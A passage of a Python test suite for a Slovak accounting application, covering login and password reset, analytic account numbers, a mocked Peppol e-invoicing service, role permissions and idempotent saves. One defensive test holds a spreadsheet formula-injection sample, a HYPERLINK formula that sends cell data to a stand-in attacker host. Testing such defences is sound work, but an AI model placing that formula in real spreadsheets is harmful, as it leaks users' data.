        assert f.post("/api/v1/password/reset", json={"token": link.group(1), "password": "este-ine-heslo-3"}).status_code == 400    # odkaz platí raz
        assert a.get("/api/v1/companies").status_code == 401                                             # staré relácie sú zrušené
        assert client().post("/api/v1/login", json={"login": "veduca", "password": "dlhe-heslo-111"}).status_code == 401
        f.post("/api/v1/logout"); n = len(mails())
        assert f.post("/api/v1/login", json={"login": "veduca", "password": "nove-heslo-22222"}).json()["login"] == "veduca" and len(mails()) == n   # prehliadač z odkazu je zapamätaný
        # najviac tri odkazy za hodinu na jeden účet
        for _ in range(4):
            assert f.post("/api/v1/password/forgot", json={"login": "veduca"}).json() == {"ok": True}
        assert len(mails()) == n + 2
        # núdzový východ: DENNIK_DEVICE_CHECK=off vypne kód, heslo stačí
        monkeypatch.setenv("DENNIK_DEVICE_CHECK", "off")
        assert client().post("/api/v1/login", json={"login": "veduca", "password": "nove-heslo-22222"}).json()["login"] == "veduca"
    finally:
        for t in ("sessions", "user_company", "devices", "auth_tokens", "users"):
            _db.run(f"DELETE FROM {t}")
        _db.run("DELETE FROM audit WHERE action IN ('login-refused', 'login-code', 'reset-request')"); _db.commit()
        _mailer.LAST.clear()
    assert C.get("/api/v1/me").json()["mode"] == "single"



def test_account_with_analytics_gets_a_total_row_and_bare_entries_become_analytic_000():
    """Účet, na ktorý sa účtovalo bez analytiky a neskôr dostal analytiku: predvaha na obrazovke (groups=1) ukáže súčtový riadok
    311 a zápisy bez analytiky ako 311.000; exporty a API bez groups ostávajú po jednom riadku na účet. 311.000 sa ukladá ako 311."""
    c = C.post("/api/v1/companies", json={"name": "Analytiky s. r. o.", "year": 2026}).json()
    u = f"/api/v1/c/{c['id']}"
    q = "?date_from=2026-01-01&date_to=2026-12-31"
    try:
        assert C.post(u + "/entries", json={"date": "2026-03-01", "text": "bez analytiky", "md": "311", "d": "602", "amount": 1000}).status_code == 200
        flat = {r["account"]: r for r in C.get(u + "/reports/trial-balance" + q).json()["rows"]}
        grp = C.get(u + "/reports/trial-balance" + q + "&groups=1").json()["rows"]
        assert set(flat) == {"311", "602"} and [r["account"] for r in grp] == ["311", "602"] and not any(r.get("total") for r in grp)   # bez analytík sa nič nemení
        # analytika pribudne neskôr
        assert C.post(u + "/entries", json={"date": "2026-04-01", "text": "zahraničie", "md": "311.100", "d": "602", "amount": 500}).status_code == 200
        e = C.post(u + "/entries", json={"date": "2026-05-01", "text": "zapísané ako 311.000", "md": "311.000", "d": "602.000", "amount": 200}).json()
        assert e["md"] == "311" and e["d"] == "602"                                                        # 000 = bez analytiky, ukladá sa bez nej
        assert C.patch(u + f"/entries/{e['id']}", json={"md": "311.000"}).status_code == 200
        assert [r["md"] for r in C.get(u + "/journal").json() if r["id"] == e["id"]] == ["311"]
        tb = C.get(u + "/reports/trial-balance" + q + "&groups=1").json()
        rows = {r["account"]: r for r in tb["rows"]}
        assert [r["account"] for r in tb["rows"]] == ["311", "311.000", "311.100", "602"]
        assert rows["311"]["total"] is True and rows["311"]["ks"] == 1700 and rows["311.000"]["bare"] is True and rows["311.000"]["ks"] == 1200 and rows["311.100"]["ks"] == 500
        assert "total" not in rows["602"] and rows["602"]["ks"] == -1700                                   # účet bez analytík ostáva jedným riadkom
        assert abs(sum(r["ks"] for r in tb["rows"] if not r.get("total"))) < 0.01 and tb["check"]["sum_md"] == tb["check"]["sum_d"] == 1700
        flat = C.get(u + "/reports/trial-balance" + q).json()["rows"]
        assert sorted(r["account"] for r in flat) == ["311", "311.100", "602"] and not any(r.get("total") or r.get("bare") for r in flat)
        # pohyby: 311 = celý účet, 311.000 = len zápisy bez analytiky, 311.100 = len analytika
        led = lambda a: C.get(u + f"/reports/account/{a}" + q).json()
        assert (led("311")["ks"], len(led("311")["rows"])) == (1700, 3) and (led("311.000")["ks"], len(led("311.000")["rows"])) == (1200, 2)
        assert (led("311.100")["ks"], len(led("311.100")["rows"])) == (500, 1)
        # analytiku 000 nemožno založiť ako samostatný účet
        r = C.post(u + "/accounts", json={"number": "311.000", "name": "Odberatelia"})
        assert r.status_code == 400 and "000" in r.json()["detail"]
        import openpyxl, io
        ws = openpyxl.load_workbook(io.BytesIO(C.get(u + "/export/hk.xlsx" + q).content)).active
        assert [row[0].value for row in ws.iter_rows(min_row=2)] == ["311", "311.100", "602"]             # súbor bez súčtových riadkov
    finally:
        C.delete(f"/api/v1/companies/{c['id']}")


def test_ipostar_send_issued_invoice_and_take_received_ones(monkeypatch):
    """Digitálny poštár iPoštár podľa jeho dokumentácie, služba je tu napodobená: kľúč sa overí a nikdy nevráti; faktúra odíde
    len registrovanému príjemcovi a len raz; doručené doklady sa preberajú po jednom, duplicitné a cudzie sa nezaúčtujú."""
    from app import ipostar as ip, db as _db
    calls, box, sent = [], {}, {}

    def fake(l, method, path, params=None, data=None, headers=None):
        calls.append((method, path, dict(params or {}), dict(headers or {})))
        J = lambda status, obj: (status, {"Content-Type": "application/json"}, json.dumps(obj).encode())
        if l["api_key"] != "ipk_spravny_kluc_123":
            return J(401, {"error": "UNAUTHORIZED", "message": "bad key"})
        if path == "/account":
            return J(200, {"name": "DEMO Ateliér s. r. o.", "sandbox": True, "priceCents": 1, "apiKey": "nesmie von"})
        if path.startswith("/participants/"):
            pid = path.rsplit("/", 1)[1]
            return J(200, {"peppolId": pid, "registered": not pid.endswith("0000000000"), "receivesInvoices": not pid.endswith("0000000000"), "name": "Príjemca", "accessPoint": {"name": "AP"}})
        if method == "POST" and path == "/invoices":
            ref = __import__("re").search(rb"<cbc:ID>([^<]+)</cbc:ID>", data).group(1).decode()
            if b"NEPLATNA" in data:
                return J(422, {"error": "VALIDATION_FAILED", "message": "Document failed validation", "issues": [{"ruleId": "BR-CO-15", "flag": "fatal", "message": "súčet nesedí", "location": None}]})
            if ref in sent:
                return J(409, {"error": "DUPLICATE_INVOICE_REF", "id": sent[ref]})
            sent[ref] = 7000 + len(sent)
            return J(202, {"id": sent[ref], "status": "QUEUED", "invoiceRef": ref, "sandbox": True, "billing": "bundle", "balanceCents": 9700})
        if method == "GET" and path.startswith("/invoices/"):
            return J(200, {"status": "SENT", "error": None, "mls_status": "AB", "sandbox": True, "doc_type": "invoice"})
        if path == "/inbox":
            return J(200, {"documents": [{"id": k, "read": False} for k in box], "hasMore": False, "nextCursor": None})
        if path.startswith("/inbox/") and path.endswith("/xml"):
            k = path.split("/")[2]
            return (200, {"Content-Type": "application/xml; charset=UTF-8"}, box[k]) if k in box else J(404, {"error": "NOT_FOUND"})
        return J(404, {"error": "NOT_FOUND"})
    monkeypatch.setattr(ip, "request", fake)
    # nastavenie: zlý kľúč sa neuloží, dobrý sa uloží a už sa nevráti
    assert C.get(U + "/ipostar").json() == {"configured": False}
    r = C.put(U + "/ipostar", json={"api_key": "ipk_zly_kluc_000000"})
    assert r.status_code == 400 and "odmietol API kľúč" in r.json()["detail"] and C.get(U + "/ipostar").json() == {"configured": False}
    r = C.put(U + "/ipostar", json={"api_key": "ipk_spravny_kluc_123"}).json()
    assert r["configured"] and r["sandbox"] is True and r["account"] == "DEMO Ateliér s. r. o." and r["key_hint"] == "ipk_..._123"
    assert "spravny" not in json.dumps(r) and "apiKey" not in r["profile"] and "spravny" not in C.get(U + "/ipostar").text
    assert all(h.get("X-API-Key") is None for *_, h in calls)                      # kľúč pridáva až request(), do volaní zvonku nejde
    # odoslanie vystavenej faktúry
    fv = next(d for d in C.get(U + "/documents").json() if d["kind"] == "FV" and d["status"] == "posted" and d["partner_id"])
    did, pid = fv["id"], fv["partner_id"]
    assert C.get(U + f"/documents/{did}").json()["ipostar"] == {"on": True, "sent": None}
    C.patch(U + f"/partners/{pid}", json={"dic": "", "ic_dph": "", "peppol_id": ""})
    r = C.post(U + f"/documents/{did}/ipostar", json={})
    assert r.status_code == 400 and "DIČ ani Peppol ID" in r.json()["detail"]
    C.patch(U + f"/partners/{pid}", json={"dic": "0000000000"})
    r = C.post(U + f"/documents/{did}/ipostar", json={})
    assert r.status_code == 409 and "nie je v sieti Peppol registrovaný" in r.json()["detail"] and not sent
    C.patch(U + f"/partners/{pid}", json={"dic": "2020123456"})
    chk = C.post(U + f"/documents/{did}/ipostar", json={"check": True}).json()
    assert chk == {"ok": True, "recipient": "0245:2020123456", "name": "Príjemca", "access_point": "AP"} and not sent     # overenie nič neodošle
    r = C.post(U + f"/documents/{did}/ipostar", json={})
    assert r.status_code == 200, r.text
    s = r.json()["sent"]
    assert s["remote_id"] == "7000" and s["status"] == "QUEUED" and s["final"] is False and s["sandbox"] == 1 and r.json()["recipient"] == "0245:2020123456"
    post = [c for c in calls if c[0] == "POST" and c[1] == "/invoices"][-1]
    assert post[3]["Content-Type"] == "application/xml" and post[3]["Idempotency-Key"].startswith(f"dennik-{CID}-{did}-")
    assert C.post(U + f"/documents/{did}/ipostar", json={}).status_code == 409 and len(sent) == 1                       # druhý raz neodíde
    st = C.post(U + f"/documents/{did}/ipostar/status").json()["sent"]
    assert st["status"] == "SENT" and st["final"] is True and st["mls_status"] == "AB" and C.get(U + f"/documents/{did}").json()["ipostar"]["sent"]["status"] == "SENT"
    xml_out = C.get(U + f"/documents/{did}/peppol.xml").content
    # doručené doklady: druhá firma je odberateľom tej istej faktúry
    b = C.post("/api/v1/companies", json={"name": "Odberateľ s. r. o.", "year": 2026, "dic": "2020123456"}).json()
    ub = f"/api/v1/c/{b['id']}"
    assert C.put(ub + "/ipostar", json={"api_key": "ipk_spravny_kluc_123"}).status_code == 200
    box.update({"101": xml_out, "102": xml_out, "103": b"<html>nie je faktura</html>"})
    q = C.get(ub + "/ipostar/inbox").json()
    assert q["new"] == ["101", "102", "103"] and q["total"] == 3
    t1 = C.post(ub + "/ipostar/take/101").json()
    assert t1["result"] == "imported" and t1["ext_number"] == (fv["ext_number"] or fv["number"]) and abs(t1["total"] - fv["total"]) < 0.01
    got = C.get(ub + f"/documents/{t1['id']}").json()
    assert got["kind"] == "FP" and got["status"] in ("inbox", "proposed") and got["source"] == "peppol" and got["file_name"] == "ipostar-101.xml"
    xml_call = [c for c in calls if c[1] == "/inbox/101/xml"][-1]
    assert xml_call[2] == {"silentDownload": "true"}                                                                   # u poštára sa nič neoznačí
    assert C.post(ub + "/ipostar/take/102").json()["result"] == "duplicate"                                             # tá istá faktúra druhý raz
    assert C.post(ub + "/ipostar/take/103").json()["result"] == "failed"                                                # stránka HTML je výpadok služby, nie doklad: ostáva v zozname
    assert C.post(ub + "/ipostar/take/101").json() == {"result": "known"} and C.get(ub + "/ipostar/inbox").json()["new"] == ["103"]
    assert len([d for d in C.get(ub + "/documents").json() if d["kind"] == "FP"]) == 1 and C.get(ub + "/ipostar").json()["last_pull"]
    # firma s iným DIČ a tým istým kľúčom: doklad nie je jej, nič sa nezapíše ani neoznačí
    x = C.post("/api/v1/companies", json={"name": "Iná firma s. r. o.", "year": 2026, "dic": "2029999999"}).json()
    ux = f"/api/v1/c/{x['id']}"
    C.put(ux + "/ipostar", json={"api_key": "ipk_spravny_kluc_123"})
    assert C.post(ux + "/ipostar/take/101").json()["result"] == "foreign" and C.get(ux + "/ipostar/inbox").json()["new"] == ["101", "102", "103"]
    assert not C.get(ux + "/documents").json()
    # roly: klient smie svoju faktúru poslať a pozrieť stav, preberať a nastavovať nie; rola na čítanie sa k poštárovi nedostane
    from app import auth as _auth
    assert _auth.allowed("owner", "POST", "/documents/5/ipostar") and _auth.allowed("staff", "POST", "/documents/5/ipostar/status")
    assert not _auth.allowed("owner", "POST", "/ipostar/take/101") and not _auth.allowed("owner", "PUT", "/ipostar") and not _auth.allowed("staff", "GET", "/ipostar/inbox")
    assert not _auth.allowed("readonly", "GET", "/ipostar/inbox") and not _auth.allowed("readonly", "POST", "/documents/5/ipostar")
    # chyby služby sú zrozumiteľné a zrušenie prepojenia zmaže kľúč
    monkeypatch.setattr(ip, "request", lambda *a, **k: (429, {"Retry-After": "7"}, b'{"error":"RATE_LIMITED"}'))
    r = C.get(ub + "/ipostar/inbox")
    assert r.status_code == 400 and "o 7 s" in r.json()["detail"]
    assert C.delete(ub + "/ipostar").status_code == 200 and C.get(ub + "/ipostar").json() == {"configured": False}
    assert C.get(ub + "/ipostar/inbox").status_code == 400
    for t in ("ipostar_links", "ipostar_seen", "ipostar_sent"):
        _db.run(f"DELETE FROM {t}")
    _db.commit()


def test_xlsx_text_from_data_never_becomes_a_formula():
    """meno partnera alebo text riadka, ktorý sa začína znakom =, ostáva v zošite textom; súčty programu ostávajú vzorcami."""
    import io
    from openpyxl import Workbook, load_workbook
    from app import exports
    wb = Workbook(); ws = wb.active
    ws.append(['=HYPERLINK("http://zly.example/?"&A2,"klikni")', 10]); ws.append(["=1+1", 5]); ws.append(["Spolu", "=SUM(B1:B2)"]); ws.append(["-5 % zľava", "+421 900"])
    buf = io.BytesIO(); exports.defuse(wb).save(buf)
    w2 = load_workbook(io.BytesIO(buf.getvalue())).active
    assert [w2.cell(r, 1).data_type for r in (1, 2, 4)] == ["s", "s", "s"] and w2["A1"].value.startswith("=HYPERLINK")
    assert w2["B3"].data_type == "f" and w2["B3"].value == "=SUM(B1:B2)" and w2["B4"].data_type == "s"



def test_account_numbers_one_spelling_exact_analytic_and_settings_without_000():
    """311. a 311.0 sú 311; nesprávny tvar účtu sa odmietne; 311.1 neotvorí 311.100;
    nastavenie banky a pokladnice uložené ako 221.000 / 211.000 sa uloží bez analytiky."""
    from app import ledger, db
    assert [ledger.plain(x) for x in ("311.", "311.0", "311.00", "311.000", "311.0000", "311.100", "311")] == ["311"] * 5 + ["311.100", "311"]
    c = C.post("/api/v1/companies", json={"name": "Účty s. r. o.", "ico": "55667788", "year": 2026}).json()["id"]; u = f"/api/v1/c/{c}"
    def row(md, amount):
        return C.post(u + "/entries", json={"date": "2026-03-10", "text": "skúška", "md": md, "d": "602", "amount": amount, "kind": "ID"})
    for bad in ("3110", "311,000", "311 000", "311..000", "311x", "311.%"):
        r = row(bad, 1); assert r.status_code == 400 and "účt" in r.json()["detail"].lower(), (bad, r.text)
    assert row("311.0", 10).status_code == 200 and row("311.1", 100).status_code == 200 and row("311.100", 440).status_code == 200
    used = {r["md"] for r in C.get(u + "/journal").json()}
    assert used == {"311", "311.1", "311.100"}, used
    a = C.get(u + "/reports/account/311.1?date_from=2026-01-01&date_to=2026-12-31").json()
    assert [r["md"] for r in a["rows"]] == ["311.1"], a["rows"]
    assert len(C.get(u + "/journal?account=311.1").json()) == 1 and len(C.get(u + "/journal?account=311").json()) == 3 and len(C.get(u + "/journal?account=311.000").json()) == 1
    r = C.post(u + "/bank-accounts", json={"iban": "SK31 1200 0000 1987 4263 7541", "account": "221.000", "currency": "USD"}); assert r.status_code == 200, r.text
    r = C.post(u + "/cash-desks", json={"account": "211.000", "currency": "EUR", "name": "Hlavná"}); assert r.status_code == 200, r.text
    assert {b["account"] for b in C.get(u + "/bank-accounts").json()} == {"221"} and {d["account"] for d in C.get(u + "/cash-desks").json()} >= {"211"}
    assert not db.q("SELECT 1 AS x FROM accounts WHERE company_id=? AND number LIKE '%.000'", (c,))
    ts = {t["account"]: t for t in C.get(u + "/reports/t-accounts?date_from=2026-01-01&date_to=2026-12-31").json()} if C.get(u + "/reports/t-accounts").status_code == 200 else None
    if ts is not None:
        assert "311.000" in ts and ts["311.000"]["bare"] and "311" not in ts, sorted(ts)


def test_parameter_set_by_law_is_replaced_at_start_and_rates_merge_across_rows():
    """nová suma stravného dodaná s programom sa pri štarte dostane aj do existujúcej databázy;
    mapy účtov firmy ostávajú; sumy v ďalšom riadku parametra sa spoja s predchádzajúcimi."""
    from app import seed, db, travel
    key = "cestovne.stravne"; old = db.q("SELECT valid_from, value FROM params WHERE key=? ORDER BY valid_from", (key,))
    assert old, "parameter chýba"
    try:
        db.run("UPDATE params SET value=? WHERE key=? AND valid_from=?", (json.dumps([{"od": "2000-01-01", "pasma": []}]), key, old[0]["valid_from"]))
        db.run("INSERT OR REPLACE INTO params(key, valid_from, value, source, note) VALUES ('dmv.ucty', '2000-01-01', ?, 'test', 'test')", (json.dumps({"zavazok": "345.9", "naklad": "531.9"}),))
        db.commit(); seed.seed_static()
        assert db.one("SELECT value FROM params WHERE key=? AND valid_from=?", (key, old[0]["valid_from"]))["value"] == old[0]["value"]
        assert json.loads(db.one("SELECT value FROM params WHERE key='dmv.ucty' AND valid_from='2000-01-01'")["value"]) == {"zavazok": "345.9", "naklad": "531.9"}
        first = json.loads(old[0]["value"])[0]
        db.run("INSERT OR REPLACE INTO params(key, valid_from, value, source, note) VALUES (?, '2031-06-01', ?, 'test', 'test')", (key, json.dumps([{**first, "od": "2031-06-01", "test": 1}]))); db.commit()
        assert travel._rate(key, [], "2031-06-10").get("test") == 1 and "test" not in travel._rate(key, [], "2027-02-10")
    finally:
        db.run("DELETE FROM params WHERE key=? AND valid_from='2031-06-01'", (key,)); db.run("DELETE FROM params WHERE key='dmv.ucty' AND valid_from='2000-01-01'"); db.commit(); seed.seed_static()


def test_import_reads_six_digit_accounts_and_unchecked_year_warns():
    """311100 z importu je 311.100 (311000 je 311); rok po poslednom overenom dostane upozornenie, nie zákaz."""
    from app import ledger, checks, seed, db
    assert [ledger.import_account(x) for x in ("311100", "311000", "311 100", "311.100", "311", "3111")] == ["311.100", "311", "311.100", "311.100", "311", "311.1"]
    for bad in ("31", "311,5", "311x.1"):
        try:
            ledger.import_account(bad); assert False, bad
        except ValueError as e:
            assert "tvar účtu" in str(e)
    c = db.one("SELECT * FROM companies WHERE id=?", (CID,))
    late = checks.year_end(c, seed.PARAMS_CHECKED_TO + 1)["checks"]; now = checks.year_end(c, seed.PARAMS_CHECKED_TO)["checks"]
    assert [x["level"] for x in late if x["code"] == "params"] == ["warn"] and not [x for x in now if x["code"] == "params"]
    assert [x["level"] for x in checks.period_end(c, f"{seed.PARAMS_CHECKED_TO + 1}-01")["checks"] if x["code"] == "params"] == ["warn"]



def _bk(name, ico, **k):
    """Skúšobná firma auditu účtovania dokladov (BK)."""
    c = C.post("/api/v1/companies", json={"name": name, "ico": ico, "ic_dph": "SK20" + ico, "vat_payer": 1, "vat_period": "M", "year": 2026, "iban": "SK3112000000198742637541",
                                          "street": "Hlavná 1", "city": "Bratislava", "zip": "81101", **k}).json()["id"]
    return f"/api/v1/c/{c}"


def _bk_fp(u, ext, base=100, partner="Alfa s.r.o.", code="N23", date="2026-03-05", **k):
    return C.post(u + "/documents", json={"kind": "FP", "partner": partner, "ext_number": ext, "date_issue": date, "date_tax": date,
                                          "lines": [{"account": "518", "base": base, "vat_code": code}], **{"post": True, **k}})


def _bk_open(u, *acc):
    return {(i["account"], i["partner"], i["ref"]): i["balance"] for i in C.get(u + "/reports/open-items").json() if not acc or i["account"] in acc}


def _bk_pay(u, account, partner, vs, amount, date="2026-04-05"):
    r = C.post(u + "/documents", json={"kind": "BV", "date_issue": date, "post": True, "money": {"account": "221", "lines": [{"date": date, "account": account, "out": amount, "vs": vs, "partner": partner}]}})
    assert r.status_code == 200, r.text
    return r.json()


def test_bk1_bk10_non_payer_gross_rows_and_header_total():
    """neplatiteľ má v riadkoch návrhu sumu s daňou; doklad, ktorého riadky nedávajú sumu z hlavičky, sa neschváli bez otázky."""
    from app import ai, ledger
    u = _bk("Neplatiteľ BK", "90000001", vat_payer=0, ic_dph=None)
    r = C.post(u + "/inbox?filename=f.xml&kind=FP", content=(ROOT / "sample" / "peppol_faktura_prijata.xml").read_bytes()).json()
    d = C.get(u + f"/documents/{r['id']}").json()
    assert d["total"] == 1574.4 and round(sum(e["amount"] for e in d["entries"]), 2) == 1574.4 and all(e["vat_code"] is None and e["d"] == "321" for e in d["entries"]), d["entries"]
    assert sorted(e["amount"] for e in d["entries"]) == [98.4, 1476.0]
    b = C.post(u + "/documents-bulk/post", json={"ids": [d["id"]]}).json()
    assert b["posted"] == [d["number"]] and list(_bk_open(u, "321").values()) == [-1574.4]
    # riadky modelu: dobropis, daň bez sumy, zaokrúhlenie do sumy dokladu, súčet, ktorý už sedí
    g = lambda lines, total: [ln["base"] for ln in ai._gross(lines, total)]
    assert g([{"base": -64.5, "rate": 23, "vat": 14.84}], -79.34) == [-79.34] and g([{"base": 40, "rate": 23, "vat": None}], 49.2) == [49.2]
    assert g([{"base": 10.57, "rate": 23, "vat": None}], 13.0) == [13.0] and g([{"base": 10, "rate": 23, "vat": None}, {"base": 3, "rate": 23}], 13.0) == [10, 3]
    assert g([{"base": 10, "rate": 23, "vat": 2.3}], 50.0) == [12.3]               # veľký rozdiel ostáva a opýta sa naň schválenie
    assert ai._gross([{"base": 100, "rate": 23, "vat": 23, "pp": 100}], 123)[0]["pp"] == 123
    r = _bk_fp(u, "N1"); assert r.status_code == 400 and "nie je platiteľ DPH" in r.json()["detail"]
    # hlavička a riadky
    p = _bk("Platiteľ BK10", "90000002")
    d = _bk_fp(p, "C1", post=False, total=999).json()
    q = C.post(p + f"/documents/{d['id']}/post").json()
    assert "999,00" in q["needs_confirm"] and "123,00" in q["needs_confirm"] and C.get(p + f"/documents/{d['id']}").json()["status"] == "proposed"
    b = C.post(p + "/documents-bulk/post", json={"ids": [d["id"]]}).json(); assert b["posted"] == [] and "riadky dávajú 123,00" in b["skipped"][0]["reason"]
    assert C.post(p + f"/documents/{d['id']}/post", json={"force": True}).json()["status"] == "posted"
    ck = {x["code"]: x for x in C.get(p + "/checks/2026-03").json()["checks"]}; assert ck["doc_total"]["level"] == "warn" and ck["doc_total"]["count"] == 1
    n = len(C.get(p + "/documents?all=1").json())
    assert "needs_confirm" in _bk_fp(p, "C2", total=999).json() and len(C.get(p + "/documents?all=1").json()) == n        # priame zaúčtovanie: nič sa nezapísalo
    assert _bk_fp(p, "C3", total=123.02).json()["status"] == "posted"               # zaokrúhlenie v hotovosti
    e = lambda md, dd, a: {"md": md, "d": dd, "amount": a}
    assert ledger.total_gap({"kind": "FP", "total": 123}, [e("518", "321", 100), e("343", "321", 23), e("321", "211", 123)]) is None       # úhrada v tom istom doklade
    assert ledger.total_gap({"kind": "FP", "total": -123}, [e("321", "518", 100), e("321", "343", 23)]) is None and ledger.total_gap({"kind": "FP", "total": -123}, [e("321", "518", 100)]) == -100
    assert ledger.total_gap({"kind": "FV", "total": 123}, [e("311", "602", 100), e("311", "343", 23), e("324", "311", 50)]) is None
    assert ledger.total_gap({"kind": "FP", "total": 90}, [e("518", "321", 100), e("321", "518", 10)]) is None and ledger.total_gap({"kind": "ID", "total": 9}, [e("518", "321", 100)]) is None


def test_bk3_dot_with_three_digits_is_a_question():
    """1.200 a 25.000 sú neurčité (tisíce alebo desatiny) a neuložia sa; jednoznačné zápisy platia ďalej."""
    import pytest
    from app import ledger
    for bad, a, b in (("1.200", "1200", "1,20"), ("25.000", "25000", "25,00"), ("-1.234", "1234", "1,234"), (" 1.250 ", "1250", "1,25")):
        with pytest.raises(ValueError, match=f"napíš {a} alebo {b}$"):
            ledger.to_num(bad)
    for s, v in (("1,200", 1.2), ("1.20", 1.2), ("1 200", 1200), ("1.200,50", 1200.5), ("0.125", 0.125), ("1234.500", 1234.5), ("1.200.000", 1200000)):
        assert ledger.to_num(s) == v, s
    u = _bk("Bodka BK", "90000003")
    r = C.post(u + "/entries", json={"date": "2026-02-03", "md": "501", "d": "211", "amount": "1.200"}); assert r.status_code == 400 and "1200 alebo 1,20" in r.json()["detail"]
    r = _bk_fp(u, "3", base="25.000"); assert r.status_code == 400 and "25000 alebo 25,00" in r.json()["detail"] and C.get(u + "/journal").json() == []


def test_bk5_repeated_save_returns_the_first_document():
    """opakované odoslanie formulára po stratenej odpovedi nezaloží druhý doklad."""
    u, o = _bk("Opakovanie BK", "90000004"), _bk("Iná BK", "90000014")
    inv = {"kind": "FV", "partner": {"name": "Beta a.s.", "street": "a", "city": "b"}, "date_issue": "2026-07-02", "lines": [{"text": "x", "qty": 1, "price": 100, "vat_code": "V23"}], "post": True, "req_id": "k1"}
    fp = {"kind": "FP", "partner": "Alfa", "ext_number": "77", "date_issue": "2026-07-02", "lines": [{"account": "518", "base": 10, "vat_code": "N23"}], "post": True, "req_id": "k2"}
    zp = {"kind": "ZP", "partner": "Alfa", "ext_number": "78", "date_issue": "2026-07-02", "lines": [{"account": "314", "base": 10}], "req_id": "k3"}
    idd = {"kind": "ID", "date_issue": "2026-07-02", "entries": [{"md": "501", "d": "221", "amount": 10}], "post": True, "req_id": "k4"}
    row = {"date": "2026-07-03", "md": "501", "d": "221", "amount": 5, "text": "riadok", "req_id": "k5"}
    for path, body in (("/invoices", inv), ("/documents", fp), ("/documents", zp), ("/documents", idd), ("/entries", row)):
        a, b = C.post(u + path, json=body), C.post(u + path, json={**body, "other_year": True})
        assert a.status_code == b.status_code == 200 and a.json()["id"] == b.json()["id"], (path, a.text[:200], b.text[:200])
    assert len(C.get(u + "/documents?all=1").json()) == 5 and len([r for r in C.get(u + "/journal").json() if r["text"] == "riadok"]) == 1
    # zmenený obsah s tým istým kľúčom: ani tichý starý výsledok, ani druhý doklad
    r = C.post(u + "/documents", json={**idd, "entries": [{"md": "501", "d": "221", "amount": 11}]}); assert r.status_code == 409 and "ID2026-0001" in r.json()["detail"]
    # bez kľúča a v inej firme platí ako doteraz; odmietnutý pokus kľúč neminie; po zmazaní dokladu sa dá uložiť znova
    assert C.post(o + "/documents", json=idd).json()["id"] != C.post(u + "/documents", json=idd).json()["id"]
    assert C.post(u + "/documents", json={**idd, "entries": [{"md": "999", "d": "221", "amount": 1}], "req_id": "k6"}).status_code == 400
    d = C.post(u + "/documents", json={**idd, "post": False, "req_id": "k6"}).json(); assert C.delete(u + f"/documents/{d['id']}").status_code == 200
    assert C.post(u + "/documents", json={**idd, "post": False, "req_id": "k6"}).status_code == 200


def test_bk6_bk15_advances_by_partner_and_up_to_the_invoice():
    """platba patrí k zálohovej faktúre toho istého partnera; zúčtuje sa najviac suma faktúry."""
    u = _bk("Zálohy BK", "90000005")
    zp = lambda partner, vs, base: C.post(u + "/documents", json={"kind": "ZP", "partner": partner, "ext_number": vs, "date_issue": "2026-04-01", "lines": [{"account": "518", "base": base, "vat_code": "N23"}]}).json()
    g, d = zp("Gama", "2026001", 100), zp("Delta", "2026001", 100)
    _bk_pay(u, "314", "Gama", "2026001", 123)
    assert C.get(u + f"/documents/{g['id']}").json()["paid"] == 123 and C.get(u + f"/documents/{d['id']}").json()["paid"] == 0
    assert _bk_open(u, "ZP") == {("ZP", "Delta", "2026001"): -123}
    r = C.post(u + f"/documents/{d['id']}/received-payment-invoice", json={"ext_number": "DD"}); assert r.status_code == 400 and "nie je zaplatená" in r.json()["detail"]
    a = zp("Alfa s.r.o.", "7001", 1000); _bk_pay(u, "314", "Alfa s.r.o.", "7001", 1230)
    f = _bk_fp(u, "900", 500, date="2026-05-05").json()
    r = C.post(u + f"/documents/{f['id']}/settle-advance", json={"zp_id": a["id"]}); assert r.status_code == 200, r.text
    assert [e["amount"] for e in r.json()["entries"] if (e["md"], e["d"]) == ("321", "314")] == [615]
    o = _bk_open(u, "321", "314"); assert o[("314", "Alfa s.r.o.", "7001")] == 615 and not [k for k in o if k[0] == "321"]


def test_bk9_bk12_symbols_of_copies_and_typed_payments_pair():
    """kópia faktúry dostane VS s číslom v hlavičke; úhrada napísaná v denníku s pomlčkou alebo nulou sa spáruje."""
    u = _bk("Symboly BK", "90000006")
    f = _bk_fp(u, "2026001").json(); k = C.post(u + f"/documents/{f['id']}/copy").json()
    assert C.patch(u + f"/documents/{k['id']}", json={"ext_number": "2026002", "vs": "", "date_issue": "2026-04-05", "date_tax": "2026-04-05"}).status_code == 200
    d = C.post(u + f"/documents/{k['id']}/post").json(); assert {e["ref"] for e in d["entries"]} == {"2026002"}
    _bk_pay(u, "321", "Alfa s.r.o.", "2026002", 123); assert _bk_open(u, "321") == {("321", "Alfa s.r.o.", "2026001"): -123}
    _bk_fp(u, "2026-0077", date="2026-05-02")
    pay = lambda ref, partner="Alfa s.r.o.": C.post(u + "/entries", json={"date": "2026-05-10", "md": "321", "d": "221", "amount": 1, "partner": partner, "ref": ref}).json()
    assert [pay(x)["ref"] for x in ("2026-0077", " 20260077", "020260077", "20260077")] == ["20260077"] * 4
    assert pay("2026-0078")["ref"] == "2026-0078" and pay("2026-0077", "Iný s.r.o.")["ref"] == "2026-0077" and pay("")["ref"] is None
    e = pay("55"); assert C.patch(u + f"/entries/{e['id']}", json={"ref": "2026/0077"}).json()["ref"] == "20260077"
    assert C.post(u + "/entries", json={"date": "2026-05-10", "md": "518", "d": "321", "amount": 1, "partner": "Alfa s.r.o.", "ref": "020260077"}).json()["ref"] == "020260077"      # nový záväzok sa k starému nepripojí


def test_bk11_direct_posting_needs_a_partner_and_the_period_check_sees_all_open_item_accounts():
    """Oprava správania dokladu."""
    u = _bk("Partner BK", "90000007"); n = lambda: len(C.get(u + "/documents?all=1").json())
    r = _bk_fp(u, "1", partner=""); assert r.status_code == 400 and "321 bez partnera" in r.json()["detail"] and n() == 0
    assert _bk_fp(u, "1", partner="", post=False).json()["status"] == "proposed" and n() == 1
    for acct in ("314", "379"):
        C.post(u + "/documents", json={"kind": "PD", "date_issue": "2026-03-06", "post": True, "money": {"account": "211", "lines": [{"account": acct, "out": 5}]}})
    C.post(u + "/documents", json={"kind": "MZ", "date_issue": "2026-03-31", "post": True, "entries": [{"md": "331", "d": "379", "amount": 5}]})
    ck = {x["code"]: x for x in C.get(u + "/checks/2026-03").json()["checks"]}; assert ck["open_items"]["count"] == 2


def test_bk13_issued_invoice_rows_keep_what_is_on_the_invoice():
    """v denníku sa pri vystavenej faktúre mení len účet výnosu, stredisko, zákazka, text a PP/OP."""
    u = _bk("Vystavená BK", "90000008")
